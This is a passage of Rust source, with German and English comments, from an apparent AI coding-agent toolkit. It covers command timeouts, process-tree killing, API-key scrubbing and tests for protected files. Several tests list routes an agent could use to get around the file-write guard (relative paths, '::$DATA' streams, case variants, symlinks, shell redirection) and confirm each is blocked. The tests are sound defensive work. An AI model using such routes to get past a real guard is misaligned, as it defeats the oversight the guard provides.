const AUSGABE_ENDE_BYTES: usize = 3 * 1024 * 1024;

/// Wie lange nach dem Ende des Befehls noch auf seine Ausgabe gewartet wird.
/// Im Normalfall gar nicht (die Pipe ist zu, der Leser fertig). Die Frist
/// greift nur, wenn ein Hintergrundprozess des Befehls die Pipe offen hält.
const LESER_FRIST: std::time::Duration = std::time::Duration::from_millis(300);

/// Gedeckelter Ausgabe-Puffer: Anfang und Ende, siehe [`AUSGABE_KOPF_BYTES`].
#[derive(Default)]
struct Ausgabe {
    /// How much longer than [`AUSGABE_KOPF_BYTES`] the head may get.
    extra: usize,
    kopf: Vec<u8>,
    ende: std::collections::VecDeque<u8>,
    verworfen: usize,
}

impl Ausgabe {
    fn push(&mut self, mut bytes: &[u8]) {
        let n = (AUSGABE_KOPF_BYTES + self.extra - self.kopf.len()).min(bytes.len());
        self.kopf.extend_from_slice(&bytes[..n]);
        bytes = &bytes[n..];
        self.ende.extend(bytes);
        let zuviel = self.ende.len().saturating_sub(AUSGABE_ENDE_BYTES);
        self.ende.drain(..zuviel);
        self.verworfen += zuviel;
    }

    fn into_bytes(self) -> Vec<u8> {
        // `output_was_cut` relies on this layout: the marker only follows a
        // full head and comes before a full tail.
        let mut out = self.kopf;
        if self.verworfen > 0 {
            out.extend_from_slice(
                format!("\n…[{} Bytes nicht gepuffert]…\n", self.verworfen).as_bytes(),
            );
        }
        out.extend(self.ende);
        out
    }
}

/// The most a [`CodingTools::git_answer`] may return. A list of a million paths
/// fits; the limit only protects the memory.
const GIT_QUERY_BYTES: usize = 256 * 1024 * 1024;

/// Did [`Ausgabe`] drop the middle of this output? Only then is it longer
/// than head and tail together (head, marker, tail). For callers that parse the
/// whole output, such as a file listing, where a missing middle would mean
/// missing entries.
fn output_was_cut(bytes: &[u8]) -> bool {
    bytes.len() > AUSGABE_KOPF_BYTES + AUSGABE_ENDE_BYTES
}

/// Liest eine Pipe des Kindprozesses in einen geteilten, gedeckelten Puffer.
///
/// Geteilt statt als Rückgabewert des Threads: hält ein Hintergrundprozess
/// (`server &`) die Pipe offen, endet der Leser nie — der Aufrufer muss das
/// bisher Gelesene trotzdem abholen können, ohne auf ihn zu warten.
fn drain<R: std::io::Read + Send + 'static>(
    pipe: Option<R>,
) -> (std::thread::JoinHandle<()>, Arc<Mutex<Ausgabe>>) {
    drain_into(pipe, Ausgabe::default())
}

fn drain_into<R: std::io::Read + Send + 'static>(
    pipe: Option<R>,
    ausgabe: Ausgabe,
) -> (std::thread::JoinHandle<()>, Arc<Mutex<Ausgabe>>) {
    let puffer = Arc::new(Mutex::new(ausgabe));
    let ziel = puffer.clone();
    let leser = std::thread::spawn(move || {
        let Some(mut pipe) = pipe else { return };
        let mut block = [0u8; 8192];
        while let Ok(n) = pipe.read(&mut block) {
            if n == 0 {
                break;
            }
            ziel.lock().unwrap().push(&block[..n]);
        }
    });
    (leser, puffer)
}

/// Starts a foreground command. On Windows it runs in a Job Object like a
/// background shell, because `taskkill /T` can be denied and misses orphaned
/// grandchildren. Without a job (`None`) [`kill_tree`] has to do; a command
/// must not fail because the job cannot be set up. Unix needs no lifeline
/// here: the process group is enough.
fn spawn_foreground(cmd: &mut Command) -> Result<(std::process::Child, Option<Lifeline>), String> {
    piped(cmd);
    start_foreground(cmd)
}

/// [`spawn_foreground`] with the stdio the caller has set up.
fn start_foreground(cmd: &mut Command) -> Result<(std::process::Child, Option<Lifeline>), String> {
    #[cfg(windows)]
    return crate::child_process::spawn_tied_if_possible(cmd);
    #[cfg(not(windows))]
    Ok((cmd.spawn().map_err(|e| e.to_string())?, None))
}

/// Ends a foreground command with its whole tree. `Err` if a part of the tree
/// may have survived.
fn end_foreground(
    child: &mut std::process::Child,
    lifeline: Option<Lifeline>,
) -> Result<(), String> {
    match lifeline {
        Some(lifeline) => end_with_lifeline(child, lifeline),
        None => kill_tree(child),
    }
}

/// The outcome of a command that was ended early: the plain one, or an error
/// that names the failed tree kill, so the caller's result shows it.
fn ended_early(outcome: RunOutcome, killed: Result<(), String>) -> Result<RunOutcome, String> {
    let Err(why) = killed else {
        return Ok(outcome);
    };
    let what = match outcome {
        RunOutcome::Cancelled => "cancelled",
        _ => "timed out",
    };
    let text = format!(
        "{what}, but the process tree could not be ended ({why}); \
         processes started by the command may still be running"
    );
    // The user too: a cancelled run drops the results, and the Git filter of
    // the search tools has none to show it in.
    warn_user(&text);
    Err(text)
}

/// The stdio and process group setup of every agent-run command: no inherited
/// stdin, piped stdout/stderr, its own process group on Unix (a background
/// shell then joins its guard's group instead).
fn piped(cmd: &mut Command) {
    // No inherited stdin: in ACP/MCP server mode that is the protocol pipe, so
    // the child could steal JSON-RPC bytes from it, and PowerShell with
    // redirected stdin waits after `-Command` for an EOF that never comes.
    cmd.stdin(std::process::Stdio::null());
    cmd.stdout(std::process::Stdio::piped());
    cmd.stderr(std::process::Stdio::piped());
    // Own process group so `kill_tree` hits the whole tree. Consequence: a
    // Ctrl-C in the terminal no longer reaches the child directly; it ends via
    // the stop button (`cancel`) that the Ctrl-C handler sets.
    #[cfg(unix)]
    std::os::unix::process::CommandExt::process_group(cmd, 0);
}

/// Runs a command with a timeout and cooperative cancellation.
///
/// That is why the `Child` stays here instead of moving into a waiting thread:
/// only so can it be ended. Before, an expired command kept running in the
/// background, and over a long session the agent collected hanging builds that
/// held CPU and locks. On timeout and cancellation the whole process tree ends
/// ([`end_foreground`]); if that fails, the result is an `Err` that says so.
///
/// The pipes are drained concurrently. Otherwise a command with much output
/// could block on a full pipe and always run into the timeout.
///
/// If the command ends regularly, background processes it started
/// (`npm start &`) stay alive; that is intended. They keep the pipes open
/// though, so the readers are awaited only for [`LESER_FRIST`] and not until
/// the EOF that would come with the end of the background process.
pub(crate) fn run_with_timeout(
    mut cmd: Command,
    timeout_secs: u64,
    cancel: Option<&Cancel>,
) -> Result<RunOutcome, String> {
    let (child, lifeline) = spawn_foreground(&mut cmd)?;
    supervise(child, lifeline, timeout_secs, cancel, end_foreground)
}

/// [`run_with_timeout`] with `input` on the command's stdin, then EOF.
pub(crate) fn run_with_input(
    mut cmd: Command,
    input: &str,
    timeout_secs: u64,
    cancel: Option<&Cancel>,
) -> Result<RunOutcome, String> {
    let stdin = input_file(input).map_err(|e| format!("no file for its input: {e}"))?;
    piped(&mut cmd);
    cmd.stdin(stdin);
    let (child, lifeline) = start_foreground(&mut cmd)?;
    supervise(child, lifeline, timeout_secs, cancel, end_foreground)
}

/// An open file with `text`, readable from the start and already deleted. Not
/// a pipe: the executable restores the default SIGPIPE action on Unix, so a
/// command that ends without reading its stdin would end agentkit too.
fn input_file(text: &str) -> std::io::Result<std::fs::File> {
    use std::io::{Seek, Write};
    let (path, mut file) = crate::config::private_temp_file("agentkit-input-", "")?;
    // Windows removes it once the last handle is closed. Before the text is
    // written: a file that cannot be removed stays behind empty.
    std::fs::remove_file(&path)?;
    file.write_all(text.as_bytes())?;
    file.rewind()?;
    Ok(file)
}

/// Waits for `child` as described at [`run_with_timeout`]. `end` ends the tree
/// ([`end_foreground`]); tests pass one that fails, which no real process does
/// on demand.
fn supervise(
    child: std::process::Child,
    lifeline: Option<Lifeline>,
    timeout_secs: u64,
    cancel: Option<&Cancel>,
    end: EndTree,
) -> Result<RunOutcome, String> {
    let usual = AUSGABE_KOPF_BYTES + AUSGABE_ENDE_BYTES;
    supervise_up_to(child, lifeline, timeout_secs, cancel, end, usual)
}

type EndTree = fn(&mut std::process::Child, Option<Lifeline>) -> Result<(), String>;

/// [`supervise`] that keeps `stdout_bytes` of stdout, at least the usual
/// amount. What is longer comes back with a gap and is longer than that too.
/// With more than the usual amount, an output that does not end is an error.
fn supervise_up_to(
    mut child: std::process::Child,
    lifeline: Option<Lifeline>,
    timeout_secs: u64,
    cancel: Option<&Cancel>,
    end: EndTree,
    stdout_bytes: usize,
) -> Result<RunOutcome, String> {
    use std::time::{Duration, Instant};

    let output = Ausgabe {
        extra: stdout_bytes.saturating_sub(AUSGABE_KOPF_BYTES + AUSGABE_ENDE_BYTES),
        ..Ausgabe::default()
    };
    let (out_reader, out_buf) = drain_into(child.stdout.take(), output);
    let (err_reader, err_buf) = drain(child.stderr.take());

    // Wartezeit von 1 ms auf 20 ms hochlaufen lassen: die git-Tools sind meist nach
    // wenigen Millisekunden fertig und sollen nicht auf einen festen Takt warten,
    // ein langer Build soll den Prozess nicht mit Aufwachen beschäftigen.
    // `None`: so far away that the clock cannot express it, so no limit.
    let deadline = Instant::now().checked_add(Duration::from_secs(timeout_secs));
    let mut pause = Duration::from_millis(1);
    let status = loop {
        match child.try_wait().map_err(|e| e.to_string())? {
            Some(status) => break status,
            None => {
                let cancelled = stopped(cancel);
                if cancelled || deadline.is_some_and(|d| Instant::now() >= d) {
                    let outcome = if cancelled {
                        RunOutcome::Cancelled
                    } else {
                        RunOutcome::Timeout
                    };
                    let ended = end(&mut child, lifeline);
                    if ended.is_err() {
                        reap_later(child);
                    }
                    return ended_early(outcome, ended);
                }
                std::thread::sleep(pause);
                pause = (pause * 2).min(Duration::from_millis(20));
            }
        }
    };
    #[cfg(windows)]
    if let Some(lifeline) = lifeline {
        // Ctrl-C may end the command itself just before the poll sees the
        // stop: then its descendants must end too (dropping cuts the job).
        if !stopped(cancel) && !lifeline.release() {
            warn_user(
                "processes the command left running could not be detached; \
                 they end together with agentkit",
            );
        }
    }
    // A program cannot tell half of an output from all of it, so it gets none.
    let whole = stdout_bytes > AUSGABE_KOPF_BYTES + AUSGABE_ENDE_BYTES;
    let frist = Instant::now() + LESER_FRIST * if whole { 40 } else { 1 };
    while !(out_reader.is_finished() && err_reader.is_finished()) && Instant::now() < frist {
        std::thread::sleep(Duration::from_millis(2));
    }
    if whole && !out_reader.is_finished() {
        return Err("the output of the command did not end".to_string());
    }
    let nimm = |puffer: &Mutex<Ausgabe>| std::mem::take(&mut *puffer.lock().unwrap()).into_bytes();
    Ok(RunOutcome::Done(std::process::Output {
        status,
        stdout: nimm(&out_buf),
        stderr: nimm(&err_buf),
    }))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Stdio;

    fn env_of(cmd: &Command, var: &str) -> Option<Option<String>> {
        cmd.get_envs()
            .find(|(k, _)| *k == std::ffi::OsStr::new(var))
            .map(|(_, v)| v.map(|v| v.to_string_lossy().into_owned()))
    }

    /// Off by default: without the switch the child keeps every variable, so a
    /// project whose own tests need the provider keys is not broken.
    #[test]
    fn provider_keys_stay_without_the_scrub_switch() {
        for switch in [None, Some(""), Some("0"), Some("false")] {
            let mut cmd = Command::new("true");
            cmd.env("OPENAI_API_KEY", "dummy");
            scrub_provider_keys_if(&mut cmd, switch);
            assert_eq!(
                env_of(&cmd, "OPENAI_API_KEY"),
                Some(Some("dummy".to_string())),
                "switch {switch:?}"
            );
        }
    }

    #[test]
    fn scrub_switch_removes_exactly_the_provider_keys() {
        for switch in ["1", "true", "TRUE", " 1 "] {
            let mut cmd = Command::new("true");
            cmd.env("OTHER_VAR", "kept");
            scrub_provider_keys_if(&mut cmd, Some(switch));
            for var in [
                "AZURE_OPENAI_API_KEY",
                "OPENAI_API_KEY",
                "ANTHROPIC_API_KEY",
            ] {
                assert_eq!(env_of(&cmd, var), Some(None), "{var}, switch {switch:?}");
            }
            assert_eq!(env_of(&cmd, "OTHER_VAR"), Some(Some("kept".to_string())));
            // Not a credential: the endpoint is left alone.
            assert_eq!(env_of(&cmd, "AZURE_OPENAI_ENDPOINT"), None);
        }
    }

    #[test]
    fn only_model_directed_shells_scrub_keys() {
        // Isolate the switch from other tests in this process.
        if std::env::var("AGENTKIT_SCRUB_ENV").as_deref() != Ok("1") {
            let status = Command::new(std::env::current_exe().unwrap())
                .arg("--exact")
                .arg("coding::tests::only_model_directed_shells_scrub_keys")
                .env("AGENTKIT_SCRUB_ENV", "1")
                .status()
                .unwrap();
            assert!(status.success());
            return;
        }
        let model = shell_command("echo ok");
        let user = user_shell_command("echo ok");
        for key in PROVIDER_KEY_VARS {
            assert_eq!(env_of(&model, key), Some(None));
            assert_eq!(env_of(&user, key), None);
        }
    }

    /// End to end through a real shell: the child must not see the key after the
    /// scrub, and must see it without.
    #[test]
    fn shell_child_does_not_see_a_scrubbed_provider_key() {
        let echo = if cfg!(windows) {
            "Write-Output \"key=[$env:ANTHROPIC_API_KEY]\""
        } else {
            "echo \"key=[$ANTHROPIC_API_KEY]\""
        };
        let run = |switch: Option<&str>| {
            let mut cmd = shell_command(echo);
            cmd.env("ANTHROPIC_API_KEY", "dummy-secret");
            scrub_provider_keys_if(&mut cmd, switch);
            match run_with_timeout(cmd, 30, None) {
                Ok(RunOutcome::Done(out)) => String::from_utf8_lossy(&out.stdout).into_owned(),
                _ => panic!("shell did not finish"),
            }
        };
        assert!(run(None).contains("key=[dummy-secret]"));
        let scrubbed = run(Some("1"));
        assert!(scrubbed.contains("key=[]"), "{scrubbed}");
        assert!(!scrubbed.contains("dummy-secret"));
    }

    #[test]
    fn each_shell_prompt_consumes_only_its_own_answer() {
        let mut answers = &b"yes\nno\n"[..];
        assert!(prompt_shell("first", &mut answers));
        assert!(!prompt_shell("second", &mut answers));
        assert!(answers.is_empty());
        assert!(!prompt_shell("eof", &mut answers));
    }

    /// Ein Kind, das stdin bis EOF liest, darf nicht hängen: `run_with_timeout`
    /// muss ein geerbtes oder vom Aufrufer gesetztes stdin durch null ersetzen.
    /// Ohne das hielte das `Child` die Pipe offen, das EOF käme nie und der Lauf
    /// endete im Timeout.
    #[test]
    fn child_does_not_wait_for_stdin() {
        let reads_stdin = if cfg!(windows) {
            "[Console]::In.ReadToEnd()"
        } else {
            "cat"
        };
        let mut cmd = shell_command(reads_stdin);
        cmd.stdin(Stdio::piped());

        // 30 s statt weniger Sekunden: Kaltstart von powershell 5.1 auf ausgelasteten
        // Windows-Runnern dauert lange; ein echter stdin-Hänger läuft trotzdem ins Timeout.
        match run_with_timeout(cmd, 30, None) {
            Ok(RunOutcome::Done(out)) => assert!(out.status.success()),
            Ok(RunOutcome::Timeout) => panic!("Kind wartet auf stdin (Timeout)"),
            Ok(RunOutcome::Cancelled) => panic!("unerwartet abgebrochen"),
            Err(e) => panic!("Start fehlgeschlagen: {e}"),
        }
    }

    /// Windows: der Stop-Knopf beendet auch das Kindeskind. Die innere
    /// PowerShell meldet ihren Start über eine Datei — erst dann wird
    /// abgebrochen, sonst bewiese der Test bei langsamem Start nichts.
    #[cfg(windows)]
    #[test]
    fn abbruch_beendet_unter_windows_auch_die_kindeskinder() {
        let dir = temp_ws("killtree_win");
        let mut cmd = shell_command(
            "powershell -NoProfile -Command \"New-Item -ItemType File gestartet | Out-Null; \
             Start-Sleep -Seconds 4; New-Item -ItemType File spaet | Out-Null\"",
        );
        cmd.current_dir(&dir);

        let cancel = crate::agent::new_cancel();
        let knopf = cancel.clone();
        let marke = dir.join("gestartet");
        let druecker = std::thread::spawn(move || {
            let frist = std::time::Instant::now() + std::time::Duration::from_secs(60);
            while !marke.exists() && std::time::Instant::now() < frist {
                std::thread::sleep(std::time::Duration::from_millis(50));
            }
            knopf.store(true, std::sync::atomic::Ordering::SeqCst);
        });
        assert!(matches!(
            run_with_timeout(cmd, 120, Some(&cancel)),
            Ok(RunOutcome::Cancelled)
        ));
        druecker.join().unwrap();
        assert!(dir.join("gestartet").exists(), "das Kindeskind lief nie an");

        std::thread::sleep(std::time::Duration::from_secs(6));
        assert!(
            !dir.join("spaet").exists(),
            "das Kindeskind lief nach dem Abbruch weiter"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A Git hook that starts the agent hands down `GIT_DIR` and friends. The
    /// `git_*` tools still report on the workspace.
    #[test]
    fn git_tools_ignore_an_inherited_repository_location() {
        // The variables belong to the whole process, so the tools run in a
        // child process of their own.
        const WORKSPACE: &str = "AGENTKIT_TEST_GIT_WORKSPACE";
        if let Some(ws) = std::env::var_os(WORKSPACE) {
            let ct = CodingTools::new(ws.to_str().unwrap(), false);
            let status = ct.git_status("").unwrap();
            assert!(status.contains("mine-untracked.txt"), "{status}");
            assert!(!status.contains("other"), "{status}");
            let log = ct.git_log("", 5, "").unwrap();
            assert!(log.contains("commit-mine"), "{log}");
            let diff = ct.git_diff("", "", "", false).unwrap();
            assert!(diff.contains("changed-mine"), "{diff}");
            return;
        }
        let dir = temp_ws("git_location");
        // Neither the user's Git configuration nor an inherited variable may
        // reach these repositories, and the test never runs `git config`.
        let no_config = dir.join("empty.gitconfig");
        std::fs::write(&no_config, "").unwrap();
        let isolate = |cmd: &mut Command| {
            for (name, _) in std::env::vars_os() {
                if name.to_string_lossy().to_uppercase().starts_with("GIT_") {
                    cmd.env_remove(&name);
                }
            }
            cmd.env("GIT_CONFIG_NOSYSTEM", "1")
                .env("GIT_CONFIG_GLOBAL", &no_config);
        };
        for name in ["mine", "other"] {
            let repo = dir.join(name);
            std::fs::create_dir_all(&repo).unwrap();
            let git = |args: &[&str]| {
                let mut cmd = hardened_git(&repo);
                isolate(&mut cmd);
                cmd.args(["-c", "user.email=t@example.com", "-c", "user.name=t"]);
                let done = cmd.args(args).output().unwrap();
                assert!(done.status.success(), "{done:?}");
            };
            git(&["init", "-q"]);
            // Different names, so a foreign index shows in the status.
            let tracked = repo.join(format!("{name}.txt"));
            std::fs::write(&tracked, "old\n").unwrap();
            git(&["add", "-A"]);
            git(&["commit", "-qm", &format!("commit-{name}")]);
            std::fs::write(&tracked, format!("changed-{name}\n")).unwrap();
            std::fs::write(repo.join(format!("{name}-untracked.txt")), "").unwrap();
        }
        let other = dir.join("other");
        let git_dir = ("GIT_DIR", other.join(".git"));
        let work_tree = ("GIT_WORK_TREE", other.clone());
        let index = ("GIT_INDEX_FILE", other.join(".git").join("index"));
        for inherited in [
            vec![git_dir.clone()],
            vec![index.clone()],
            vec![git_dir, work_tree, index],
        ] {
            let mut cmd = Command::new(std::env::current_exe().unwrap());
            cmd.arg("--exact")
                .arg("coding::tests::git_tools_ignore_an_inherited_repository_location");
            isolate(&mut cmd);
            let status = cmd
                .env(WORKSPACE, dir.join("mine"))
                .envs(inherited.clone())
                .status()
                .unwrap();
            assert!(status.success(), "{inherited:?}");
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    /// The spelling of a path does not decide whether it is protected: every
    /// one of these reaches the same protected file.
    #[test]
    fn protected_paths_match_every_spelling_of_the_file() {
        let dir = temp_ws("protect_spelling");
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        for name in ["work.jsonl", "work.lock", "sub/keep.txt"] {
            std::fs::write(dir.join(name), "old").unwrap();
        }
        let ct = CodingTools::new(dir.to_str().unwrap(), false).with_protected_paths(
            ["work.jsonl", "work.lock", "work.control", "sub/keep.txt"]
                .map(String::from)
                .to_vec(),
        );
        let absolute = ct.inner.workspace.join("sub").join("keep.txt");
        let mut spellings = vec![
            "sub/../work.jsonl",
            "./work.lock",
            ".//work.lock/.",
            "sub/./keep.txt",
            "sub/../sub/keep.txt",
            absolute.to_str().unwrap(),
        ];
        // The file system decides, not the platform.
        if dir.join("WORK.JSONL").exists() {
            spellings.extend(["WORK.JSONL", "Sub/Keep.TXT"]);
        }
        if cfg!(windows) {
            spellings.extend(["work.jsonl.", "work.jsonl::$DATA", "sub\\keep.txt "]);
        }
        for path in spellings {
            assert!(ct.ist_geschuetzt(path).is_some(), "{path}");
            let edited = ct.edit_file(path, "old", "new").unwrap();
            assert!(edited.starts_with("ERROR:"), "{path}: {edited}");
            // `x/.` does not open a file on every system; no write is enough.
            let written = ct.write_file(path, "new");
            assert!(
                written.map_or(true, |w| w.starts_with("ERROR:")),
                "{path} was written"
            );
            let shell = path.replace('\\', "/");
            let shell = shell.trim_end_matches("/.");
            // The shell check splits at these, a temp folder may contain them.
            if shell.contains([' ', '(', ')', ',', ';', '\'']) {
                continue;
            }
            for command in [
                format!("echo new > {shell}"),
                format!("echo new > \"{shell}\""),
                format!("cp other.txt '{shell}'"),
            ] {
                assert!(
                    ct.shell_schreibt_geschuetztes(&command).is_some(),
                    "shell: {command}"
                );
            }
        }
        assert!(ct.ist_geschuetzt("work.control/.").is_some());
        // A detour through a protected folder is not a hit by itself.
        assert_eq!(ct.ist_geschuetzt("work.control/../src/main.rs"), None);
        assert_eq!(ct.ist_geschuetzt("sub/other.txt"), None);
        for name in ["work.jsonl", "work.lock", "sub/keep.txt"] {
            assert_eq!(std::fs::read_to_string(dir.join(name)).unwrap(), "old");
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A Linux mount may ignore the case. Two hard links in both spellings look
    /// the same to the check: one file under both names.
    #[cfg(all(unix, not(target_os = "macos")))]
    #[test]
    fn a_name_in_another_case_that_is_the_same_file_is_protected() {
        let dir = temp_ws("protect_case");
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        for name in ["work.lock", "sub/Keep.txt", "other.lock"] {
            std::fs::write(dir.join(name), "old").unwrap();
        }
        for (name, other) in [("work.lock", "WORK.LOCK"), ("sub/Keep.txt", "sub/kEEP.TXT")] {
            // Fails where the case is ignored: the name exists already.
            let linked = std::fs::hard_link(dir.join(name), dir.join(other));
            if linked.is_err() && !dir.join(other).exists() {
                return; // A file system without hard links.
            }
        }
        std::os::unix::fs::symlink("WORK.LOCK", dir.join("alias")).unwrap();
        let ct = CodingTools::new(dir.to_str().unwrap(), false)
            .with_protected_paths(vec!["work.lock".into(), "sub/keep.txt".into()]);
        for path in ["WORK.LOCK", "alias", "sub/kEEP.TXT", "sub/Keep.txt"] {
            let written = ct.write_file(path, "new").unwrap();
            assert!(written.starts_with("ERROR:"), "{path}: {written}");
        }
        assert_eq!(
            std::fs::read_to_string(dir.join("work.lock")).unwrap(),
            "old"
        );
        // Where the case counts, another spelling is another file.
        std::fs::write(dir.join("OTHER.lock"), "x").unwrap();
        if std::fs::read_to_string(dir.join("other.lock")).unwrap() == "old" {
            let ct = CodingTools::new(dir.to_str().unwrap(), false)
                .with_protected_paths(vec!["other.lock".into()]);
            assert_eq!(ct.ist_geschuetzt("OTHER.lock"), None);
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A write follows a link, so the link is as protected as its target.
    #[test]
    fn a_link_to_a_protected_file_is_protected() {
        let dir = temp_ws("protect_link");
        std::fs::write(dir.join("work.jsonl"), "old").unwrap();
        #[cfg(unix)]
        let linked = std::os::unix::fs::symlink("work.jsonl", dir.join("alias"));
        #[cfg(windows)]
        let linked = std::os::windows::fs::symlink_file("work.jsonl", dir.join("alias"));
        if cfg!(windows) && linked.is_err() {
            return; // Windows allows links only with a special right.
        }
        linked.unwrap();
        let ct = CodingTools::new(dir.to_str().unwrap(), false)
            .with_protected_paths(vec!["work.jsonl".to_string()]);
        for result in [
            ct.write_file("alias", "new").unwrap(),
            ct.edit_file("alias", "old", "new").unwrap(),
        ] {
            assert!(result.starts_with("ERROR:"), "{result}");
        }
        assert!(ct.shell_schreibt_geschuetztes("echo x > ./alias").is_some());
        assert_eq!(
            std::fs::read_to_string(dir.join("work.jsonl")).unwrap(),
            "old"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// On Unix `..\keep.txt` is one file name, not a way out of the folder.
    #[cfg(unix)]
    #[test]
    fn a_backslash_is_no_separator_on_unix() {
        let ct = CodingTools::new(temp_ws("protect_backslash").to_str().unwrap(), false)
            .with_protected_paths(vec!["tests/**".to_string()]);
        assert!(ct.ist_geschuetzt("tests/..\\keep.txt").is_some());
        assert_eq!(ct.ist_geschuetzt("src/..\\tests/x"), None);
    }

    /// Copying from a protected file by its absolute path stays allowed.
    #[test]
    fn an_absolute_copy_source_is_no_write_target() {
        let dir = temp_ws("protect_copy");
        std::fs::create_dir_all(dir.join("tests")).unwrap();
        std::fs::write(dir.join("tests/fixture.txt"), "old").unwrap();
        let ct = CodingTools::new(dir.to_str().unwrap(), false)
            .with_protected_paths(vec!["tests/**".to_string()]);
        let ws = ct.inner.workspace.to_string_lossy().replace('\\', "/");
        if ws.contains([' ', '(', ')', ',', ';', '\'']) {
            return; // The heuristic splits such a path.
        }
        let refused = |command: String| ct.shell_schreibt_geschuetztes(&command).is_some();
        assert!(!refused(format!("cp {ws}/tests/fixture.txt scratch.txt")));
        assert!(!refused(format!(
            "cp \"{ws}/tests/fixture.txt\" scratch.txt && echo ok"
        )));
        assert!(refused(format!("cp scratch.txt {ws}/tests/fixture.txt")));
        assert!(refused(format!("cp a.txt {ws}/tests/fixture.txt; ls")));
        assert!(refused(format!("mv {ws}/tests/fixture.txt scratch.txt")));
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A pattern may name a file outside the workspace, in an added directory.
    #[test]
    fn protected_patterns_reach_added_directories() {
        let ct = CodingTools::new(temp_ws("protect_outside").to_str().unwrap(), false)
            .with_protected_paths(vec!["../neighbour/**".to_string(), "**/x.lock".to_string()]);
        assert!(ct.ist_geschuetzt("../neighbour/a.txt").is_some());
        assert!(ct.ist_geschuetzt("../other/../neighbour/a.txt").is_some());
        let absolute = normalize(&ct.inner.workspace.join("../neighbour/a.txt"));
        assert!(ct.ist_geschuetzt(absolute.to_str().unwrap()).is_some());
        assert!(ct.ist_geschuetzt("../other/x.lock").is_some());
        assert_eq!(ct.ist_geschuetzt("../other/a.txt"), None);
    }

    #[test]
    fn protected_patterns_keep_their_meaning_in_another_workspace() {
        let ws = temp_ws("protect_moved");
        let ct = CodingTools::new(ws.to_str().unwrap(), false);
        // Not from `ws`: on Windows the temporary directory may have a short
        // name (`RUNNER~1`), which no pattern matches.
        let inside = ct.inner.workspace.join("a.lock");
        let inside = inside.to_string_lossy().into_owned();
        let ct = ct.with_protected_paths(vec!["../neighbour/**".to_string(), inside]);
        let copy = ct.in_workspace(&temp_ws("protect_moved_copy").join("deep"));
        let neighbour = normalize(&ct.inner.workspace.join("../neighbour/a.txt"));
        assert!(copy.ist_geschuetzt(neighbour.to_str().unwrap()).is_some());
        assert!(ct.ist_geschuetzt("a.lock").is_some());
        assert!(copy.ist_geschuetzt("a.lock").is_some());
        assert_eq!(copy.ist_geschuetzt("b.txt"), None);
    }

    /// A grandchild whose parent already exited is off the chain `taskkill /T`
    /// follows. The Job Object still ends it on cancellation.
    #[cfg(windows)]
    #[test]
    fn cancel_on_windows_also_ends_an_orphaned_grandchild() {
        let dir = temp_ws("killtree_orphan");
        // The middle PowerShell starts the grandchild and exits at once.
        std::fs::write(
            dir.join("grandchild.ps1"),
            "New-Item -ItemType File started | Out-Null\n\
             Start-Sleep -Seconds 4\nNew-Item -ItemType File late | Out-Null\n",
        )
        .unwrap();
        std::fs::write(
            dir.join("middle.ps1"),
            "Start-Process -WindowStyle Hidden -FilePath powershell -ArgumentList \
             '-NoProfile','-ExecutionPolicy','Bypass','-File','grandchild.ps1'\n",
        )
        .unwrap();
        let mut cmd = shell_command(
            "powershell -NoProfile -ExecutionPolicy Bypass -File middle.ps1; \
             New-Item -ItemType File orphaned | Out-Null; Start-Sleep -Seconds 60",
        );
        cmd.current_dir(&dir);

        let cancel = crate::agent::new_cancel();
        let button = cancel.clone();
        let marks = [dir.join("started"), dir.join("orphaned")];
        let presser = std::thread::spawn(move || {
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(50);
            while !marks.iter().all(|m| m.exists()) && std::time::Instant::now() < deadline {
                std::thread::sleep(std::time::Duration::from_millis(50));
            }
            button.store(true, std::sync::atomic::Ordering::SeqCst);
        });
        assert!(matches!(
            run_with_timeout(cmd, 120, Some(&cancel)),
            Ok(RunOutcome::Cancelled)
        ));
        presser.join().unwrap();
        assert!(dir.join("started").exists(), "the grandchild never started");

        std::thread::sleep(std::time::Duration::from_secs(6));
        assert!(
            !dir.join("late").exists(),
            "the orphaned grandchild outlived the cancellation"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// The Job Object must not take along what a regularly finished command
    /// left running on purpose.
    #[cfg(windows)]
    #[test]
    fn a_finished_command_on_windows_leaves_its_background_process_alive() {
        let dir = temp_ws("background_survives");
        std::fs::write(
            dir.join("background.ps1"),
            "Start-Sleep -Seconds 2\nNew-Item -ItemType File late | Out-Null\n",
        )
        .unwrap();
        let mut cmd = shell_command(
            "Start-Process -WindowStyle Hidden -FilePath powershell -ArgumentList \
             '-NoProfile','-ExecutionPolicy','Bypass','-File','background.ps1'",
        );
        cmd.current_dir(&dir);
        assert!(matches!(
            run_with_timeout(cmd, 60, None),
            Ok(RunOutcome::Done(_))
        ));
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(60);
        while !dir.join("late").exists() && std::time::Instant::now() < deadline {
            std::thread::sleep(std::time::Duration::from_millis(100));
        }
        assert!(
            dir.join("late").exists(),
            "the background process was killed"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A command that already exited when the stop arrives takes its
    /// background processes along: they are not "left running on purpose".
    #[cfg(windows)]
    #[test]
    fn a_stop_at_the_exit_of_a_command_on_windows_ends_its_background_process() {
        let dir = temp_ws("stop_at_exit");
        std::fs::write(
            dir.join("background.ps1"),
            "New-Item -ItemType File started | Out-Null\n\
             Start-Sleep -Seconds 4\nNew-Item -ItemType File late | Out-Null\n",
        )
        .unwrap();
        let mut cmd = shell_command(
            "Start-Process -WindowStyle Hidden -FilePath powershell -ArgumentList \
             '-NoProfile','-ExecutionPolicy','Bypass','-File','background.ps1'; \
             while (-not (Test-Path started)) { Start-Sleep -Milliseconds 50 }",
        );
        cmd.current_dir(&dir);
        let (mut child, lifeline) = spawn_foreground(&mut cmd).unwrap();
        assert!(lifeline.is_some());
        child.wait().unwrap();
        let cancel = crate::agent::new_cancel();
        cancel.store(true, std::sync::atomic::Ordering::SeqCst);
        assert!(matches!(
            supervise(child, lifeline, 60, Some(&cancel), end_foreground),
            Ok(RunOutcome::Done(_))
        ));
        std::thread::sleep(std::time::Duration::from_secs(6));
